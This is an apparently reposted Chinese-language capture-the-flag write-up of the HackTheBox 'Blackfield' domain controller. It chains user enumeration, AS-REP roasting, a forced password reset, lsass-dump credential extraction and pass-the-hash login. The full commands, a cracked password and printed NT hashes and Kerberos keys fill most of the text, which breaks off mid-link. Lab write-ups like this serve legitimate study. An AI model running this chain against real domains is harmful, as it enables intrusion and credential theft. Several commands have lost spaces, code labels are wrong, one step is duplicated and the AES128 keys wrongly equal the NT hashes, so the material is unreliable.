---
title: 【靶机实战】HTB Blackfield，一台 Windows 域控的完整沦陷
url: https://mp.weixin.qq.com/s/WwYmus9qHC-yMcRbAa3tUQ
source: Doonsec's feed
date: 2026-11-28
fetch_date: 2026-11-29T09:39:49.537283
---

# 【靶机实战】HTB Blackfield，一台 Windows 域控的完整沦陷

# 【靶机实战】HTB Blackfield，一台 Windows 域控的完整沦陷

原创

七月星空
七月星空

N1bbl3

![]()

在小说阅读器读本章

去阅读

![]()

在公众号小说中沉浸阅读

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOquQ41sffZ5TOdd6icZU3rv7bAxAmwWVUlGLU6poKzqmqnmViaBzRxcicxADyJWj1NyiciaMgTgiafrzoH4RZXJx56lBlv1iauqbQB0Qzc/640?wx_fmt=png&from=appmsg)

本系列选取 HackTheBox 上的优质靶机，完整记录打通过程，供学习参考。

Blackfield 是一台高度还原企业域环境的 Windows 域控靶机，Hard 难度。玩家从外围侦察和匿名会话探测入手，经域用户枚举拿到第一个域账户，再在域内横向拿到备份账户的凭据，立足后滥用备份特权读出域哈希，直取域管，场景紧贴内网渗透实际。

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqsjDJACeKnmfWpCMp7yXlVmAMRg8vA1dHwwx7gF99XXv90ibJia8jibE2KIefazl6vXdyPRFsxE2qxfATHGOOK3vA8uySlficzXQicQ/640?wx_fmt=png&from=appmsg)

## 侦察

首先进行全端口扫描。

●●●CSS

```
nmap -p- --min-rate10000 -sV -sT 10.129.229.17
```

开放了一堆域控常见端口，机器应该是域内的 DC。再用 nxc 空会话确认一下域名和主机名：

●●●JAVASCRIPT

```
nxc smb 10.129.229.17 -u guest -p ''
```

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqv7iaOOLps27dTw8vJtwyFXaoMj9gnELL4nMiaPgdyIzoSBmnlSN57eOI46jwcYYZJic8kJUEsGlH5u0rm9GNZPibicHFLBMv910gMw/640?wx_fmt=png&from=appmsg)

空会话能连，域名 BLACKFIELD.local，主机 DC01。

## 用户枚举

### RID 爆破

guest 能连上，但能做的事不多。--shares 列不出有用的共享，来宾身份也没法直接枚举用户，只能按 RID 爆破：

●●●SQL

```
nxc smb 10.129.229.17-u guest -p ''--shares
nxc smb 10.129.229.17-u guest -p ''--rid-brute
```

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqtVIwIKg0h48gxefhnmUyDn26Mu0ERIfL5PE0icSglOZ2ichoFqrKMDbX7HyeHH2f4WKeaibUapWic66YCacAHu3ialsXiaHPf9aywho/640?wx_fmt=png&from=appmsg)

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqtMBRx4CpYsibkwUG6F4COyHg7W7icUI7M7Jia8Yfn3XjBKqG0bZLsZ9UnTyYnMA7t8AoXa98G1ca71Uz29ogbfpqNdYEwKOfUI2U/640?wx_fmt=png&from=appmsg)

--rid-brute 拿到的用户列表如下，后面会把它存成 user.txt 继续用：

●●●RUBY

```
Administrator
Guest
krbtgt
DC01$
audit2020
support
svc_backup
lydériclefebvre
PC01$
PC02$
PC03$
PC04$
PC05$
PC06$
PC07$
PC08$
PC09$
PC10$
PC11$
PC12$
PC13$
SRV-WEB$
SRV-FILE$
SRV-EXCHANGE$
SRV-INTRANET$
```

到这里 smb、ldap 都拿不到有效信息，只有爆破出来的一批用户名还算有用。没有凭据、只有用户名表的时候，就该试 AS-REP Roasting 了：域里如果有账户没开 Kerberos 预认证，任何人都能以它的名义向 KDC 要一份 AS-REP，这份回复用该账户的密钥加密，拿回本地慢慢爆破就行，整个过程不碰域控，也不会触发锁定。

### AS-REP Roasting

先用 kerbrute 确认域内哪些用户名是真实存在的，它走 Kerberos 预认证验证，不会触发账户锁定。这里用的是 userenum：

●●●SQL

```
./kerbrute_linux_386 userenum --dc 10.129.229.17 -d BLACKFIELD.local user.txt

KERBRUTE

Version: v1.0.3 (9dad6e1) -11/21/26- Ronnie Flathers @ropnop

2026/11/2122:26:10>Using KDC(s):
2026/11/2122:26:10>10.129.229.17:88

2026/11/2122:26:15>  [+] VALID USERNAME:       svc_backup@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       Guest@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       PC01$@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       DC01$@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       support@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       audit2020@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       Administrator@BLACKFIELD.local
2026/11/2122:26:20>  [+] VALID USERNAME:       PC02$@BLACKFIELD.local
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqv5rdM9O2ibonqBvO7Gm9nmjia6DYJcAQHHMmUt0f9QWHGGkB4uebb17J8urH4NKpVNOXyibjMSPWWJiaeMLO4xRzQpXnoAk6z0Vxw/640?wx_fmt=png&from=appmsg)

枚举出有效用户之后，就可以用 GetNPUsers 请求不需要 Kerberos 预认证的账户的 AS-REP，并把可离线爆破的哈希导出来：

●●●PYTHON

```
impacket-GetNPUsers BLACKFIELD.local/ -no-pass -usersfile user.txt -dc-ip 10.129.229.17 -format hashcat -outputfile asrep.txt
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqsObbV37Nmw8pf1dibh0knXicyMVKUclzK3JfCAicBkLiaNckufib2JpmCjg3GEyaSt3U87AGDEfNRbBaicHzMDYN6bAuIa00Q4tibf40/640?wx_fmt=png&from=appmsg)

hashcat 跑完拿到 support 的密码 `#00^BlackKnight`：

●●●PYTHON

```
hashcat hash --show
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqtU7NfZrAFuJeic624LzR5q2J7XqftOH34NrHeKNqZoJictRraGcAafYnd2QSjkOhJZ3Ree7ib2S88F6cAsOUvjpHCZ36vZ8s3qVc/640?wx_fmt=png&from=appmsg)

## 域内横向

### BloodHound 测绘

●●●SQL

```
nxc smb 10.129.229.17-u support -p '#00^BlackKnight'--shares
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOquNPHxCfEBxgficy96Bz1uanAFBXjpyJdkWjHCwYDHRovGnRF2wBxdRPyLzK2LAqHyxlnFJicuibiaDxnMuZopgeJDmrfClJfibGNtg/640?wx_fmt=png&from=appmsg)

有凭据了，先看 smb 比 guest 多了什么：

●●●SQL

```
nxc smb 10.129.229.17-u support -p '#00^BlackKnight'--shares
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqvhK6vyqIuzeV9AsCzp4zCquqKJ4qEJUCJRrEDiaYia6icfsSt9vrCAjKGcTbmY95mJqtUv5n0icGHf0ibDjB7fia9o1vdIgM8Oe7SRA/640?wx_fmt=png&from=appmsg)

共享和 guest 看到的差不多，但这个账户在域里的关系还没看。用 bloodhound-python 把域内信息收一遍：

●●●PYTHON

```
bloodhound-python -u support -p '#00^BlackKnight' -c all -ns 10.129.229.17 -d BLACKFIELD.local --zip
```

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqsTLicaVKYdl7a9jH4l8ldJSm8nJDjL2lSOQUn5lkIvKn8CEWoe88rT8W0xf5Lvb4JRoxqzTyO2RmDXryuOLzAeUQ40tsqTomIw/640?wx_fmt=png&from=appmsg)

BloodHound 里能找到一条 support 到 audit2020 的路，用的是重置密码权限。这个账户最后是要用 evil-winrm 登进去的，先把它的密码换掉。重置密码的工具不少，这里用 impacket 的 changepasswd。

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqu7uEL7dTuLANPMZscqBSH8GHVQnCVhpXjvfNic3T1Vye8Tp2Gqzz8EJmh7AlATKUMqIXZbw6nTuQMQYTa8ykaBag4sSdibopqsE/640?wx_fmt=png&from=appmsg)

### 重置 audit2020 密码

●●●SHELL

```
impacket-changepasswd BLACKFIELD.local/audit2020@10.129.229.17 -newpass 'admin123' -altuser 'BLACKFIELD.local/support' -altpass '#00^BlackKnight' -reset -protocol smb-samr -dc-ip 10.129.229.17
```

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqtgXDBjOwqBPopWtVGaR2IUfG6o57wRRxaxY3IDUWiaF537ibkctoS3lJ1qgvqwIb3piblTMXL7y2ibVMlEicQIaejDZXZSVgGia9GvY/640?wx_fmt=png&from=appmsg)

重置完成后用新密码验证下 audit2020 的 smb 权限：

●●●SQL

```
nxc smb 10.129.229.17-u audit2020 -p 'admin123'--shares
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqugvlceyQ2b9ibqPmeORsCyhe4KW5Q2lKkGyiamCsOs3usBjxQY1gKZkicPpzkltianDQ88GoU6xWMSt7akfK4cUdywBchp6Fm1L28/640?wx_fmt=png&from=appmsg)

这里直接多了一个 forensic 的共享，进去看看：

●●●SHELL

```
smb: \> cd memory_analysis
```

![](https://mmbiz.qpic.cn/mmbiz_png/8dUnUc5TOqsxIqXuNjjGmdwzw7uViagPoiaoqTQSQTV287WibeEoSfIicvEHJIHVkonk8lbFUVlJr3NPSJ4JvSic4VXg5z75PH6Q6XBv7gkbibT2U/640?wx_fmt=png&from=appmsg)

### 解析 lsass 转储

共享里有个 lsass.zip，对应 Windows 的 lsass.exe。这个进程在用户登录后会把 NT/LM 哈希、Kerberos 密钥缓存在内存里，拿到转储文件就能离线读出凭据。

audit2020 没有 WinRM 权限，登不上 DC，只能走离线：把 lsass.zip 拉回来用 pypykatz 解析。

●●●PYTHON

```
┌──(root㉿july)-[/home/july/桌面]
└─# pypykatz lsa minidump lsass.DMP
INFO:pypykatz:Parsing file lsass.DMP
FILE: ======== lsass.DMP ========
== LogonSession ==
authentication_id 406458 (633ba)
session_id 2
username svc_backup
domainname BLACKFIELD
logon_server DC01
logon_time 2020-02-23T18:00:03.423728+00:00
sid S-1-5-21-4194615774-2175524697-3563712290-1413
luid 406458
    == MSV ==
        Username: svc_backup
        Domain: BLACKFIELD
        LM: NA
        NT: 9658d1d1dcd9250115e2205d9f48400d
        SHA1: 463c13a9a31fc3252c68ba0a44f0221626a33e5c
        DPAPI: a03cd8e9d30171f3cfe8caad92fef62100000000
    == Kerberos ==
        Username: svc_backup
        Domain: BLACKFIELD.LOCAL
        AES128 Key: 9658d1d1dcd9250115e2205d9f48400d
        AES256 Key: 20a3e879a3a0ca4f51db1e63514a27ac18eef553d8f30c29805c398c97599e91

... UMFD / DWM 等机器本地会话省略 ...

== LogonSession ==
authentication_id 153705 (25869)
session_id 1
username Administrator
domainname BLACKFIELD
logon_server DC01
logon_time 2020-02-23T17:59:04.506080+00:00
sid S-1-5-21-4194615774-2175524697-3563712290-500
luid 153705
    == MSV ==
        Username: Administrator
        Domain: BLACKFIELD
        LM: NA
        NT: 7f1e4ff8c6a8e6b6fcae2d9c0572cd62
        SHA1: db5c89a961644f0978b4b69a4d2a2239d7886368
        DPAPI: 240339f898b6ac4ce3f34702e4a8955000000000
    == Kerberos ==
        Username: Administrator
        Domain: BLACKFIELD.LOCAL
        AES128 Key: 7f1e4ff8c6a8e6b6fcae2d9c0572cd62
        AES256 Key: ec841e1e29ad7d6323a243b6b4ab44583982944408269850ab7c78a2cf45615

... 重复的 DC01$ 会话与十六进制密码 blob 省略 ...
```

svc\_backup 的 NT 哈希到手了。

## 获取 Shell

用 svc\_backup 的哈希过 WinRM 登录：

●●●CSS

```
evil-winrm -i10.129.229.17 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d
```

![](https://mmbiz.qpic.cn/sz_mmbiz_png/8dUnUc5TOqtGKhs8glq9rmWuUKhRvXJyxDoNP2o...